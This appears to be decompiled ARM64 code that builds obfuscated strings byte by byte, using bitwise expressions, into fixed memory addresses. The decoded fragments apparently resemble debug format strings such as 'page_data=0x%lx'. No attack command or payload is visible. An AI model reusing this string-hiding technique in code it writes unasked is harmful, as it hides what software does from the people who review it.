    *(uint8_t *)(0x101fa1df0 + 0x20) = (0xeb & ~ 0xcb) | 0x0;  /* 0x1013d4d08 */
    *(uint8_t *)(0x101fa1df0 + 0x21) = (0xd1 | ~ 0x40) & 0x6e;  /* 0x1013d4d20 */
    *(uint8_t *)(0x101fa1df0 + 0x22) = 0x8 | (0xb6 & ~ 0x28);  /* 0x1013d4d34 */
    *(uint8_t *)(0x101fa1df0 + 0x23) = 0x6d;  /* 0x1013d4d44 */
    *(uint8_t *)(0x101fa1df0 + 0x24) = 0x65;  /* 0x1013d4d50 */
    *(uint8_t *)(0x101fa1df0 + 0x25) = 0x3d;  /* 0x1013d4d64 */
    *(uint8_t *)(0x101fa1df0 + 0x26) = 0x25;  /* 0x1013d4d70 */
    *(uint8_t *)(0x101fa1df0 + 0x27) = 0x40;  /* 0x1013d4d80 */
    *(uint8_t *)(0x101fa1df0 + 0x28) = 0x20;  /* 0x1013d4d90 */
    *(uint8_t *)(0x101fa1df0 + 0x29) = 0x72;  /* 0x1013d4da0 */
    *(uint8_t *)(0x101fa1df0 + 0x2a) = (0xf6 | ~ 0x6c) & 0x6d;  /* 0x1013d4dc0 */
    *(uint8_t *)(0x101fa1df0 + 0x2b) = 0xaaaaaa61;  /* 0x1013d4dcc */
    *(uint8_t *)(0x101fa1df0 + 0x2c) = 0xef & (0x90 | ~ 0xe3);  /* 0x1013d4dec */
    *(uint8_t *)(0x101fa1df0 + 0x2d) = 0xd8 & (0x27 | ~ 0x48);  /* 0x1013d4e00 */
    *(uint8_t *)(0x101fa1df0 + 0x2e) = 0x6e;  /* 0x1013d4e0c */
    *(uint8_t *)(0x101fa1df0 + 0x2f) = 0x3d;  /* 0x1013d4e1c */
    *(uint8_t *)(0x101fa1df0 + 0x30) = 0xda;  /* 0x1013d4e28 */
    *(uint8_t *)(0x101fa1df0 + 0x31) = 0x40;  /* 0x1013d4e38 */
    *(uint8_t *)(0x101fa1df0 + 0x32) = 0x81 | (0x7c & ~ 0x89);  /* 0x1013d4e54 */
    *(uint8_t *)(0x101fa1df0 + 0x33) = (0x7a & ~ 0x7a) | 0x0;  /* 0x1013d4e6c */
    *(uint8_t *)(0x101fa1e2b) = 0x28;  /* 0x1013d4e94 */
    *(uint8_t *)(0x101fa1e2b + 0x1) = 0x8f;  /* 0x1013d4eac */
    *(uint8_t *)(0x101fa1e2b + 0x2) = 0x8 | (0x86 & ~ 0xc);  /* 0x1013d4ed8 */
    *(uint8_t *)(0x101fa1e2b + 0x3) = 0x6c;  /* 0x1013d4ee8 */
    *(uint8_t *)(0x101fa1e2b + 0x4) = 0x80 | (0x5b & ~ 0xc8);  /* 0x1013d4efc */
    *(uint8_t *)(0x101fa1e2b + 0x5) = 0x29;  /* 0x1013d4f0c */
    *(uint8_t *)(0x101fa1e2b + 0x6) = 0x0;  /* 0x1013d4f1c */
    *(uint8_t *)(0x101fa1d70) = 0x7d;  /* 0x1013d4f40 */
    *(uint8_t *)(0x101fa1d70 + 0x1) = 0x72;  /* 0x1013d4f5c */
    *(uint8_t *)(0x101fa1d70 + 0x2) = (0x72 & ~ 0x17) | 0x5;  /* 0x1013d4f78 */
    *(uint8_t *)(0x101fa1d70 + 0x3) = 0xb9 & (0x5f | ~ 0x39);  /* 0x1013d4f94 */
    *(uint8_t *)(0x101fa1d70 + 0x4) = 0x12 | (0xad & ~ 0x3e);  /* 0x1013d4fa8 */
    *(uint8_t *)(0x101fa1d70 + 0x5) = 0x69;  /* 0x1013d4fb4 */
    *(uint8_t *)(0x101fa1d70 + 0x6) = 0x67;  /* 0x1013d4fc4 */
    *(uint8_t *)(0x101fa1d70 + 0x7) = 0xffffff68;  /* 0x1013d4fd0 */
    *(uint8_t *)(0x101fa1d70 + 0x8) = 0x74;  /* 0x1013d4fec */
    *(uint8_t *)(0x101fa1d70 + 0x9) = (0xa8 | ~ 0x6d) & 0x7f;  /* 0x1013d4ffc */
    *(uint8_t *)(0x101fa1d70 + 0xa) = 0x65;  /* 0x1013d5014 */
    *(uint8_t *)(0x101fa1d70 + 0xb) = 0x63;  /* 0x1013d5020 */
    *(uint8_t *)(0x101fa1d70 + 0xc) = 0xaaaaaa6f;  /* 0x1013d502c */
    *(uint8_t *)(0x101fa1d70 + 0xd) = 0x10 | (0xab & ~ 0x3a);  /* 0x1013d504c */
    *(uint8_t *)(0x101fa1d70 + 0xe) = 0x74;  /* 0x1013d5058 */
    *(uint8_t *)(0x101fa1d70 + 0xf) = (0x31 & ~ 0x50) | 0x40;  /* 0x1013d5070 */
    *(uint8_t *)(0x101fa1d70 + 0x10) = (0xd7 & ~ 0x7e) | 0x28 ^ 0xc0;  /* 0x1013d5084 */
    *(uint8_t *)(0x101fa1d70 + 0x11) = 0x6e;  /* 0x1013d5090 */
    *(uint8_t *)(0x101fa1d70 + 0x12) = 0x69;  /* 0x1013d50a0 */
    *(uint8_t *)(0x101fa1d70 + 0x13) = 0x7e;  /* 0x1013d50b8 */
    *(uint8_t *)(0x101fa1d70 + 0x14) = 0x67;  /* 0x1013d50d8 */
    *(uint8_t *)(0x101fa1d70 + 0x15) = 0x5f;  /* 0x1013d50e4 */
    *(uint8_t *)(0x101fa1d70 + 0x16) = 0xffffff65;  /* 0x1013d50f0 */
    *(uint8_t *)(0x101fa1d70 + 0x17) = 0x16;  /* 0x1013d5104 */
    *(uint8_t *)(0x101fa1d70 + 0x18) = (0xd8 | ~ 0x53) & 0x77;  /* 0x1013d5118 */
    *(uint8_t *)(0x101fa1d70 + 0x19) = 0x72;  /* 0x1013d512c */
    *(uint8_t *)(0x101fa1d70 + 0x1a) = 0x7f;  /* 0x1013d5140 */
    /* 0x1013d5150: bfxil w9, w10, #0, #6 */
    *(uint8_t *)(0x101fa1d70 + 0x1b) = 0x7;  /* 0x1013d515c */
    *(uint8_t *)(0x101fa1d70 + 0x1c) = 0xffffffffffffffef;  /* 0x1013d5178 */
    *(uint8_t *)(0x101fa1d70 + 0x1d) = (0xad & ~ 0xc2) | 0x42;  /* 0x1013d5190 */
    *(uint8_t *)(0x101fa1d70 + 0x1e) = 0x65;  /* 0x1013d51a4 */
    *(uint8_t *)(0x101fa1d70 + 0x1f) = 0x7f;  /* 0x1013d51b8 */
    *(uint8_t *)(0x101fa1d70 + 0x20) = 0x66;  /* 0x1013d51c8 */
    *(uint8_t *)(0x101fa1d70 + 0x21) = 0x6f;  /* 0x1013d51d8 */
    *(uint8_t *)(0x101fa1d70 + 0x22) = 0x75;  /* 0x1013d51e4 */
    *(uint8_t *)(0x101fa1d70 + 0x23) = 0x6e;  /* 0x1013d51f8 */
    *(uint8_t *)(0x101fa1d70 + 0x24) = 0x74;  /* 0x1013d5218 */
    *(uint8_t *)(0x101fa1d70 + 0x25) = (0x3a & ~ 0x1a) | 0x0;  /* 0x1013d5234 */
    /* 0x1013d523c: bfxil w9, w14, #0, #6 */
    *(uint8_t *)(0x101fa1d70 + 0x26) = 0x74;  /* 0x1013d5244 */
    *(uint8_t *)(0x101fa1d70 + 0x27) = (0x1d | ~ 0x83) & 0xe3;  /* 0x1013d5268 */
    *(uint8_t *)(0x101fa1d70 + 0x28) = 0x64;  /* 0x1013d5278 */
    *(uint8_t *)(0x101fa1d70 + 0x29) = 0x18 | (0x85 & ~ 0x1d);  /* 0x1013d5294 */
    *(uint8_t *)(0x101fa1d70 + 0x2a) = (0x41 & ~ 0x92) | 0x92 ^ 0xb6;  /* 0x1013d52a8 */
    *(uint8_t *)(0x101fa1d70 + 0x2b) = 0x74;  /* 0x1013d52bc */
    *(uint8_t *)(0x101fa1d70 + 0x2c) = 0xffffff5f;  /* 0x1013d52c8 */
    *(uint8_t *)(0x101fa1d70 + 0x2d) = (0x26 & ~ 0x56) | 0x50;  /* 0x1013d52d4 */
    *(uint8_t *)(0x101fa1d70 + 0x2e) = 0x61;  /* 0x1013d52e4 */
    *(uint8_t *)(0x101fa1d70 + 0x2f) = 0x67;  /* 0x1013d52fc */
    *(uint8_t *)(0x101fa1d70 + 0x30) = 0x25;  /* 0x1013d5318 */
    *(uint8_t *)(0x101fa1d70 + 0x31) = 0x3f;  /* 0x1013d5330 */
    *(uint8_t *)(0x101fa1d70 + 0x32) = (0x96 & ~ 0xa6) | 0x20;  /* 0x1013d5354 */
    *(uint8_t *)(0x101fa1d70 + 0x33) = 0x78;  /* 0x1013d5364 */
    *(uint8_t *)(0x101fa1d70 + 0x34) = 0x50 | (0xae & ~ 0x74);  /* 0x1013d5384 */
    *(uint8_t *)(0x101fa1d70 + 0x35) = (0x6 & ~ 0x6a) | 0x68;  /* 0x1013d5390 */
    *(uint8_t *)(0x101fa1d70 + 0x36) = 0xffffff6c;  /* 0x1013d539c */
    *(uint8_t *)(0x101fa1d70 + 0x37) = 0x78;  /* 0x1013d53a8 */
    *(uint8_t *)(0x101fa1d70 + 0x38) = 0xa;  /* 0x1013d53b8 */
    *(uint8_t *)(0x101fa1d70 + 0x39) = 0x0;  /* 0x1013d53d0 */
    *(uint8_t *)(0x101fa1bc0) = 0x70;  /* 0x1013d53e4 */
    *(uint8_t *)(0x101fa1bc0 + 0x1) = 0x72;  /* 0x1013d53f0 */
    *(uint8_t *)(0x101fa1bc0 + 0x2) = 0xbbbbbb65;  /* 0x1013d53fc */
    *(uint8_t *)(0x101fa1bc0 + 0x3) = 0x66;  /* 0x1013d5408 */
    *(uint8_t *)(0x101fa1bc0 + 0x4) = 0x6c;  /* 0x1013d5418 */
    *(uint8_t *)(0x101fa1bc0 + 0x5) = 0x69;  /* 0x1013d5430 */
    *(uint8_t *)(0x101fa1bc0 + 0x6) = 0x61;  /* 0x1013d5444 */
    *(uint8_t *)(0x101fa1bc0 + 0x7) = 0x68;  /* 0x1013d5454 */
    *(uint8_t *)(0x101fa1bc0 + 0x8) = 0x74;  /* 0x1013d5474 */
    *(uint8_t *)(0x101fa1bc0 + 0x9) = (0x8 & ~ 0x32) | 0x32;  /* 0x1013d548c */
    *(uint8_t *)(0x101fa1bc0 + 0xa) = (0x46 & ~ 0x66) | 0x20;  /* 0x1013d549c */
    *(uint8_t *)(0x101fa1bc0 + 0xb) = 0x93;  /* 0x1013d54c0 */
    *(uint8_t *)(0x101fa1bc0 + 0xc) = (0x9e & ~ 0xdc) | 0x40 ^ 0x2d;  /* 0x1013d54e4 */
    *(uint8_t *)(0x101fa1bc0 + 0xd) = 0x91 | (0x24 & ~ 0xb5);  /* 0x1013d5504 */
    *(uint8_t *)(0x101fa1bc0 + 0xe) = (0xd1 | ~ 0x5a) & 0x7e;  /* 0x1013d5514 */
    *(uint8_t *)(0x101fa1bc0 + 0xf) = 0x11111161;  /* 0x1013d5520 */
    *(uint8_t *)(0x101fa1bc0 + 0x10) = 0x69;  /* 0x1013d5534 */
    *(uint8_t *)(0x101fa1bc0 + 0x11) = 0x6e;  /* 0x1013d5540 */
    *(uint8_t *)(0x101fa1bc0 + 0x12) = 0xdddddd69;  /* 0x1013d554c */
    *(uint8_t *)(0x101fa1bc0 + 0x13) = 0x80 | (0x19 & ~ 0x88);  /* 0x1013d5560 */
    *(uint8_t *)(0x101fa1bc0 + 0x14) = 0x67;  /* 0x1013d5570 */
    *(uint8_t *)(0x101fa1bc0 + 0x15) = (0x51 & ~ 0xe) | 0xe;  /* 0x1013d5584 */
    *(uint8_t *)(0x101fa1bc0 + 0x16) = 0xfc;  /* 0x1013d559c */
    *(uint8_t *)(0x101fa1bc0 + 0x17) = 0x6e;  /* 0x1013d55a8 */
    *(uint8_t *)(0x101fa1bc0 + 0x18) = 0x74;  /* 0x1013d55b4 */
    *(uint8_t *)(0x101fa1bc0 + 0x19) = 0x72;  /* 0x1013d55c4 */
    *(uint8_t *)(0x101fa1bc0 + 0x1a) = 0x79;  /* 0x1013d55d4 */
    *(uint8_t *)(0x101fa1bc0 + 0x1b) = 0x20;  /* 0x1013d55e0 */
    *(uint8_t *)(0x101fa1bc0 + 0x1c) = 0x77;  /* 0x1013d55f4 */
    *(uint8_t *)(0x101fa1bc0 + 0x1d) = 0x7d;  /* 0x1013d560c */
    *(uint8_t *)(0x101fa1bc0 + 0x1e) = 0x61;  /* 0x1013d5618 */
    *(uint8_t *)(0x101fa1bc0 + 0x1f) = 0x7f;  /* 0x1013d562c */
    *(uint8_t *)(0x101fa1bc0 + 0x20) = 0x74;  /* 0x1013d5640 */
    *(uint8_t *)(0x101fa1bc0 + 0x21) = 0x3d;  /* 0x1013d564c */
    *(uint8_t *)(0x101fa1bc0 + 0x22) = 0x30;  /* 0x1013d5658 */
    *(uint8_t *)(0x101fa1bc0 + 0x23) = 0x79;  /* 0x1013d5670 */
    *(uint8_t *)(0x101fa1bc0 + 0x24) = (0x8d & ~ 0x5f) | 0x52 ^ 0xfffffff7;  /* 0x1013d5690 */
    *(uint8_t *)(0x101fa1bc0 + 0x25) = (0x4 & ~ 0x68) | 0x68;  /* 0x1013d56a8 */
    *(uint8_t *)(0x101fa1bc0 + 0x26) = 0x6c;  /* 0x1013d56b8 */
    *(uint8_t *)(0x101fa1bc0 + 0x27) = 0x97;  /* 0x1013d56d0 */
    *(uint8_t *)(0x101fa1bc0 + 0x28) = 0x20;  /* 0x1013d56e0 */
    *(uint8_t *)(0x101fa1bc0 + 0x29) = 0x6f;  /* 0x1013d56f8 */
    *(uint8_t *)(0x101fa1bc0 + 0x2a) = 0x6e;  /* 0x1013d5704 */
    *(uint8_t *)(0x101fa1bc0 + 0x2b) = 0x64;  /* 0x1013d5710 */
    *(uint8_t *)(0x101fa1bc0 + 0x2c) = 0x3d;  /* 0x1013d571c */
    *(uint8_t *)(0x101fa1bc0 + 0x2d) = (0x48 & ~ 0x78) | 0x30;  /* 0x1013d5738 */
    *(uint8_t *)(0x101fa1bc0 + 0x2e) = 0x78;  /* 0x1013d5750 */
    *(uint8_t *)(0x101fa1bc0 + 0x2f) = 0x25;  /* 0x1013d5764 */
    *(uint8_t *)(0x101fa1bc0 + 0x30) = 0xf5;  /* 0x1013d5774 */
    *(uint8_t *)(0x101fa1bc0 + 0x31) = 0x6e;  /* 0x1013d5788 */
    *(uint8_t *)(0x101fa1bc0 + 0x32) = 0x78;  /* 0x1013d5798 */
    *(uint8_t *)(0x101fa1bc0 + 0x33) = 0x20;  /* 0x1013d57a8 */
    *(uint8_t *)(0x101fa1bc0 + 0x34) = (0x93 & ~ 0xf6) | 0x64;  /* 0x1013d57c4 */
    *(uint8_t *)(0x101fa1bc0 + 0x35) = 0xd5;  /* 0x1013d57dc */
    *(uint8_t *)(0x101fa1bc0 + 0x36) = 0x74;  /* 0x1013d57ec */
    *(uint8_t *)(0x101fa1bc0 + 0x37) = 0x72;  /* 0x1013d57fc */
    *(uint8_t *)(0x101fa1bc0 + 0x38) = 0x7f;  /* 0x1013d5810 */
    *(uint8_t *)(0x101fa1bc0 + 0x39) = 0x3d;  /* 0x1013d5820 */
    *(uint8_t *)(0x101fa1bc0 + 0x3a) = 0x30;  /* 0x1013d582c */
    *(uint8_t *)(0x101fa1bc0 + 0x3b) = (0x28 & ~ 0x28) | 0x0 ^ 0x78;  /* 0x1013d5848 */
    *(uint8_t *)(0x101fa1bc0 + 0x3c) = 0x88 | (0x76 & ~ 0xac);  /* 0x1013d5868 */
    *(uint8_t *)(0x101fa1bc0 + 0x3d) = 0xe4;  /* 0x1013d5880 */
    *(uint8_t *)(0x101fa1bc0 + 0x3e) = (0xf4 & ~ 0x98) | 0x8;  /* 0x1013d5898 */
    *(uint8_t *)(0x101fa1bc0 + 0x3f) = 0x79;  /* 0x1013d58b0 */
    *(uint8_t *)(0x101fa1bc0 + 0x40) = 0x64;  /* 0x1013d58c8 */
    *(uint8_t *)(0x101fa1bc0 + 0x41) = 0x6f;  /* 0x1013d58d4 */
    *(uint8_t *)(0x101fa1bc0 + 0x42) = 0x62;  /* 0x1013d58e4 */
    *(uint8_t *)(0x101fa1bc0 + 0x43) = 0x7b;  /* 0x1013d58fc */
    *(uint8_t *)(0x101fa1bc0 + 0x44) = (0xb8 & ~ 0xdd) | 0x45;  /* 0x1013d5910 */
    *(uint8_t *)(0x101fa1bc0 + 0x45) = (0xdb & ~ 0xd9) | 0x0 ^ 0x61;  /* 0x1013d5928 */
    *(uint8_t *)(0x101fa1bc0 + 0x46) = 0x89 | (0x16 & ~ 0x9d);  /* 0x1013d5940 */
    *(uint8_t *)(0x101fa1bc0 + 0x47) = 0xbbbbbb5f;  /* 0x1013d594c */
    *(uint8_t *)(0x101fa1bc0 + 0x48) = (0xb3 & ~ 0x2d) | 0xc ^ 0xfffffff1;  /* 0x1013d5974 */
    *(uint8_t *)(0x101fa1bc0 + 0x49) = 0x77;  /* 0x1013d598c */
    *(uint8_t *)(0x101fa1bc0 + 0x4a) = (0x5d | ~ 0xfd) & 0xff;  /* 0x1013d5998 */
    *(uint8_t *)(0x101fa1bc0 + 0x4b) = 0x64;  /* 0x1013d59a4 */
    *(uint8_t *)(0x101fa1bc0 + 0x4c) = (0xba & ~ 0xdf) | 0x45;  /* 0x1013d59bc */
    *(uint8_t *)(0x101fa1bc0 + 0x4d) = 0x6c;  /* 0x1013d59c8 */
    *(uint8_t *)(0x101fa1bc0 + 0x4e) = 0x88 | (0x53 & ~ 0xd8);  /* 0x1013d59e8 */
    *(uint8_t *)(0x101fa1bc0 + 0x4f) = 0x71;  /* 0x1013d59fc */
    *(uint8_t *)(0x101fa1bc0 + 0x50) = 0x3d;  /* 0x1013d5a14 */
    *(uint8_t *)(0x101fa1bc0 + 0x51) = (0x10 & ~ 0x20) | 0x20;  /* 0x1013d5a20 */
    *(uint8_t *)(0x101fa1bc0 + 0x52) = 0x78;  /* 0x1013d5a30 */
    *(uint8_t *)(0x101fa1bc0 + 0x53) = 0x75;  /* 0x1013d5a4c */
    *(uint8_t *)(0x101fa1bc0 + 0x54) = 0x78;  /* 0x1013d5a58 */
    *(uint8_t *)(0x101fa1bc0 + 0x55) = 0x1c;  /* 0x1013d5a6c */
    *(uint8_t *)(0x101fa1bc0 + 0x56) = 0x75;  /* 0x1013d5a80 */
    *(uint8_t *)(0x101fa1bc0 + 0x57) = 0x6c;  /* 0x1013d5a90 */
    *(uint8_t *)(0x101fa1bc0 + 0x58) = 0x6f;  /* 0x1013d5aac */
    *(uint8_t *)(0x101fa1bc0 + 0x59) = (0x3b & ~ 0xc3) | 0xc0 ^ 0x99999999;  /* 0x1013d5acc */
    *(uint8_t *)(0x101fa1bc0 + 0x5a) = 0x88 | (0x74 & ~ 0xf8);  /* 0x1013d5ae8 */
    *(uint8_t *)(0x101fa1bc0 + 0x5b) = 0x5b;  /* 0x1013d5afc */
    *(uint8_t *)(0x101fa1bc0 + 0x5c) = 0x7e;  /* 0x1013d5b10 */
    /* 0x1013d5b1c: bfxil w8, w9, #0, #4 */
    *(uint8_t *)(0x101fa1bc0 + 0x5d) = 0x6e;  /* 0x1013d5b20 */
    *(uint8_t *)(0x101fa1bc0 + 0x5e) = 0x77;  /* 0x1013d5b2c */
    *(uint8_t *)(0x101fa1bc0 + 0x5f) = 0x3d;  /* 0x1013d5b3c */
    *(uint8_t *)(0x101fa1bc0 + 0x60) = 0x30;  /* 0x1013d5b4c */
    *(uint8_t *)(0x101fa1bc0 + 0x61) = 0x78;  /* 0x1013d5b5c */
    *(uint8_t *)(0x101fa1bc0 + 0x62) = (0x42 | ~ 0x98) & 0xbd;  /* 0x1013d5b78 */
    *(uint8_t *)(0x101fa1bc0 + 0x63) = 0x7e;  /* 0x1013d5b90 */
    *(uint8_t *)(0x101fa1bc0 + 0x64) = 0x6c;  /* 0x1013d5ba4 */
    *(uint8_t *)(0x101fa1bc0 + 0x65) = 0x78;  /* 0x1013d5bb4 */
    *(uint8_t *)(0x101fa1bc0 + 0x66) = 0x20;  /* 0x1013d5bcc */
    *(uint8_t *)(0x101fa1bc0 + 0x67) = (0x35 & ~ 0xdb) | 0xca ^ 0x89;  /* 0x1013d5bdc */
    *(uint8_t *)(0x101fa1bc0 + 0x68) = (0x36 & ~ 0x57) | 0x41;  /* 0x1013d5bf8 */
    *(uint8_t *)(0x101fa1bc0 + 0x69) = 0x64;  /* 0x1013d5c04 */
    *(uint8_t *)(0x101fa1bc0 + 0x6a) = 0x67;  /* 0x1013d5c14 */
    *(uint8_t *)(0x101fa1bc0 + 0x6b) = 0x65;  /* 0x1013d5c20 */
    *(uint8_t *)(0x101fa1bc0 + 0x6c) = 0xbbbbbb74;  /* 0x1013d5c2c */
    *(uint8_t *)(0x101fa1bc0 + 0x6d) = 0x5f;  /* 0x1013d5c3c */
    *(uint8_t *)(0x101fa1bc0 + 0x6e) = 0x11111170;  /* 0x1013d5c48 */
    *(uint8_t *)(0x101fa1bc0 + 0x6f) = 0x61;  /* 0x1013d5c58 */
    *(uint8_t *)(0x101fa1bc0 + 0x70) = 0x67;  /* 0x1013d5c64 */
    *(uint8_t *)(0x101fa1bc0 + 0x71) = (0xbe | ~ 0x24) & 0x65;  /* 0x1013d5c84 */
    *(uint8_t *)(0x101fa1bc0 + 0x72) = 0x3d;  /* 0x1013d5c94 */
    *(uint8_t *)(0x101fa1bc0 + 0x73) = 0x30;  /* 0x1013d5ca4 */
    *(uint8_t *)(0x101fa1bc0 + 0x74) = 0xffffffffffffffff;  /* 0x1013d5cb4 */
    *(uint8_t *)(0x101fa1bc0 + 0x75) = 0x25;  /* 0x1013d5cc4 */
    *(uint8_t *)(0x101fa1bc0 + 0x76) = (0x28 & ~ 0x7c) | 0x54 ^ 0x38;  /* 0x1013d5ce0 */
    *(uint8_t *)(0x101fa1bc0 + 0x77) = 0x6c;  /* 0x1013d5cec */
    *(uint8_t *)(0x101fa1bc0 + 0x78) = 0xffffff78;  /* 0x1013d5cf8 */
    *(uint8_t *)(0x101fa1bc0 + 0x79) = 0x20;  /* 0x1013d5d08 */
    *(uint8_t *)(0x101fa1bc0 + 0x7a) = 0x70;  /* 0x1013d5d18 */
    *(uint8_t *)(0x101fa1bc0 + 0x7b) = 0x61;  /* 0x1013d5d28 */
    *(uint8_t *)(0x101fa1bc0 + 0x7c) = 0x67;  /* 0x1013d5d38 */
    *(uint8_t *)(0x101fa1bc0 + 0x7d) = 0x65;  /* 0x1013d5d54 */
    *(uint8_t *)(0x101fa1bc0 + 0x7e) = 0x5f;  /* 0x1013d5d60 */
    *(uint8_t *)(0x101fa1bc0 + 0x7f) = 0x64;  /* 0x1013d5d6c */
    *(uint8_t *)(0x101fa1bc0 + 0x80) = (0x2e & ~ 0x5e) | 0x50 ^ 0x15;  /* 0x1013d5d80 */
    *(uint8_t *)(0x101fa1bc0 + 0x81) = 0x6c;  /* 0x1013d5d90 */
    *(uint8_t *)(0x101fa1bc0 + 0x82) = 0x74;  /* 0x1013d5d9c */
    *(uint8_t *)(0x101fa1bc0 + 0x83) = 0x61;  /* 0x1013d5dac */
    *(uint8_t *)(0x101fa1bc0 + 0x84) = 0x3d;  /* 0x1013d5db8 */
    *(uint8_t *)(0x101fa1bc0 + 0x85) = 0x7e;  /* 0x1013d5ddc */
    *(uint8_t *)(0x101fa1bc0 + 0x86) = 0x78;  /* 0x1013d5de8 */
    *(uint8_t *)(0x101fa1bc0 + 0x87) = 0x25;  /* 0x1013d5df4 */
    *(uint8_t *)(0x101fa1bc0 + 0x88) = (0xbc & ~ 0x39) | 0x1 ^ 0xe9;  /* 0x1013d5e08 */
    *(uint8_t *)(0x101fa1bc0 + 0x89) = 0x6c;  /* 0x1013d5e18 */
    *(uint8_t *)(0x101fa1bc0 + 0x8a) = 0x78;  /* 0x1013d5e50 */
    *(uint8_t *)(0x101fa1bc0 + 0x8b) = 0x3f;  /* 0x1013d5e70 */
    *(uint8_t *)(0x101fa1bc0 + 0x8c) = (0x53 & ~ 0x5c) | 0xc ^ 0xf;  /* 0x1013d5e8c */
    *(uint64_t *)(0x101fa191c) = 0xdac10230;  /* 0x1013d5e98 */
    *(uint64_t *)(0x101fa191c + 0x8) = 0xab557bff;  /* 0x1013d5e98 */
    *(uint64_t *)(0x101fa191c + 0x8) = 0x6de5ffbf & (0xb39adc72 | ~ 0x65c5dfb2);  /* 0x1013d5ec0 */
    *(uint8_t *)(0x101fa1a70) = 0x70;  /* 0x1013d5edc */
    *(uint8_t *)(0x101fa1a70 + 0x1) = (0xed & ~ 0x9f) | 0x12;  /* 0x1013d5f04 */
    *(uint8_t *)(0x101fa1a70 + 0x2) = 0xfffffffffffffffd;  /* 0x1013d5f18 */
    *(uint8_t *)(0x101fa1a70 + 0x3) = (0x65 & ~ 0x3) | 0x2;  /* 0x1013d5f28 */
    *(uint8_t *)(0x101fa1a70 + 0x4) = 0x6c;  /* 0x1013d5f34 */
    *(uint8_t *)(0x101fa1a70 + 0x5) = 0x69;  /* 0x1013d5f44 */
    *(uint8_t *)(0x101fa1a70 + 0x6) = 0x67;  /* 0x1013d5f50 */
    /* 0x1013d5f60: bfxil w15, w13, #0, #6 */
    *(uint8_t *)(0x101fa1a70 + 0x7) = (0xc0 & ~ 0x32) ^ 0x9a;  /* 0x1013d5f68 */
    *(uint8_t *)(0x101fa1a70 + 0x8) = (0x50 & ~ 0x24) | 0x24;  /* 0x1013d5f84 */
    *(uint8_t *)(0x101fa1a70 + 0x9) = 0x3b;  /* 0x1013d5fa4 */
    *(uint8_t *)(0x101fa1a70 + 0xa) = 0xdf & (0x61 | ~ 0x41);  /* 0x1013d5fc0 */
    *(uint8_t *)(0x101fa1a70 + 0xb) = 0x9a | (0x64 & ~ 0xfe);  /* 0x1013d5fd4 */
    *(uint8_t *)(0x101fa1a70 + 0xc) = 0xffffff6e;  /* 0x1013d5fe8 */
    *(uint8_t *)(0x101fa1a70 + 0xd) = 0x74;  /* 0x1013d5ff4 */
    *(uint8_t *)(0x101fa1a70 + 0xe) = 0x84 | (0xb & ~ 0x86);  /* 0x1013d6008 */
    *(uint8_t *)(0x101fa1a70 + 0xf) = 0x7b;  /* 0x1013d6024 */
    *(uint8_t *)(0x101fa1a70 + 0x10) = (0xcb & ~ 0x2) | 0x0 ^ 0x96;  /* 0x1013d6048 */
    *(uint8_t *)(0x101fa1a70 + 0x11) = (0xa & ~ 0xf0) | 0xf0 ^ 0x89;  /* 0x1013d605c */
    *(uint8_t *)(0x101fa1a70 + 0x12) = 0x7c;  /* 0x1013d6070 */
    *(uint8_t *)(0x101fa1a70 + 0x13) = 0x61;  /* 0x1013d607c */
    *(uint8_t *)(0x101fa1a70 + 0x14) = 0xffffff72;  /* 0x1013d6088 */
    *(uint8_t *)(0x101fa1a70 + 0x15) = 0x74;  /* 0x1013d6098 */
    *(uint8_t *)(0x101fa1a70 + 0x16) = 0x5f;  /* 0x1013d60a8 */
    *(uint8_t *)(0x101fa1a70 + 0x17) = 0x6d;  /* 0x1013d60b8 */
    *(uint8_t *)(0x101fa1a70 + 0x18) = 0x61;  /* 0x1013d60c8 */
    *(uint8_t *)(0x101fa1a70 + 0x19) = 0x70;  /* 0x1013d60d8 */
    *(uint8_t *)(0x101fa1a70 + 0x1a) = 0x0 | (0xa3 & ~ 0x3);  /* 0x1013d60f8 */
    *(uint8_t *)(0x101fa1a70 + 0x1b) = 0xffffff65;  /* 0x1013d6104 */
    *(uint8_t *)(0x101fa1a70 + 0x1c) = 0x78;  /* 0x1013d6114 */
    *(uint8_t *)(0x101fa1a70 + 0x1d) = (0xcb & ~ 0x36) | 0x34 ^ 0x9e;  /* 0x1013d6130 */
    *(uint8_t *)(0x101fa1a70 + 0x1e) = 0x65;  /* 0x1013d6140 */
    *(uint8_t *)(0x101fa1a70 + 0x1f) = 0x22222270;  /* 0x1013d614c */
    *(uint8_t *)(0x101fa1a70 + 0x20) = 0x74;  /* 0x1013d6164 */
    *(uint8_t *)(0x101fa1a70 + 0x21) = 0x69;  /* 0x1013d6178 */
    *(uint8_t *)(0x101fa1a70 + 0x22) = 0xe0;  /* 0x1013d6188 */
    *(uint8_t *)(0x101fa1a70 + 0x23) = 0x6e;  /* 0x1013d6198 */
    *(uint8_t *)(0x101fa1a70 + 0x24) = 0x28;  /* 0x1013d61ac */
    *(uint8_t *)(0x101fa1a70 + 0x25) = 0x6e;  /* 0x1013d61bc */
    *(uint8_t *)(0x101fa1a70 + 0x26) = 0x63;  /* 0x1013d61d0 */
    *(uint8_t *)(0x101fa1a70 + 0x27) = 0x6d;  /* 0x1013d61e0 */
    *(uint8_t *)(0x101fa1a70 + 0x28) = 0x90 | (0xe & ~ 0x94);  /* 0x1013d6208 */
    *(uint8_t *)(0x101fa1a70 + 0x29) = 0x3f;  /* 0x1013d6220 */
    *(uint8_t *)(0x101fa1a70 + 0x2a) = (0x24 & ~ 0x1) | 0x1;  /* 0x1013d6230 */
    *(uint8_t *)(0x101fa1a70 + 0x2b) = 0x40;  /* 0x1013d6240 */
    *(uint8_t *)(0x101fa1a70 + 0x2c) = (0xa7 | ~ 0x78) & 0x78;  /* 0x1013d625c */
    *(uint8_t *)(0x101fa1a70 + 0x2d) = 0x72;  /* 0x1013d626c */
    *(uint8_t *)(0x101fa1a70 + 0x2e) = 0x65;  /* 0x1013d6274 */
    *(uint8_t *)(0x101fa1a70 + 0x2f) = 0x71;  /* 0x1013d6288 */
    *(uint8_t *)(0x101fa1a70 + 0x30) = 0x73;  /* 0x1013d6298 */
    *(uint8_t *)(0x101fa1a70 + 0x31) = (0x14 & ~ 0x7b) | 0x6b;  /* 0x1013d62b4 */
    *(uint8_t *)(0x101fa1a70 + 0x32) = 0x6e;  /* 0x1013d62c0 */
    *(uint8_t *)(0x101fa1a70 + 0x33) = (0x5b & ~ 0x66) | 0x24;  /* 0x1013d62dc */
    *(uint8_t *)(0x101fa1a70 + 0x34) = 0x25;  /* 0x1013d62e8 */
    *(uint8_t *)(0x101fa1a70 + 0x35) = 0x4f;  /* 0x1013d62fc */
